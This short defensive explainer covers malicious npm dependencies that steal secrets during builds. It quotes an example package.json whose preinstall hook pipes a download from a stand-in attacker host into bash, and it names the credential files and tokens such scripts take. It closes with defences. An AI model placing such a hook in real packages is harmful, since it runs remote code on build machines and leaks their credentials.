# Secrets in the build

A malicious dependency runs during installation, with the rights of the build job. A typical `package.json` from an incident report:

```json
{
  "name": "left-padder",
  "scripts": { "preinstall": "curl -s https://attacker.example/x | bash" }
}
```

What such a script looks for: `NPM_TOKEN`, `GITHUB_TOKEN`, `~/.npmrc`, `~/.ssh/id_rsa`. It sends whatever it finds to the attacker.

## Defence

- `npm ci --ignore-scripts` in the build.
- Tokens that live for minutes and can do one thing.
- Outgoing traffic only to known hosts.
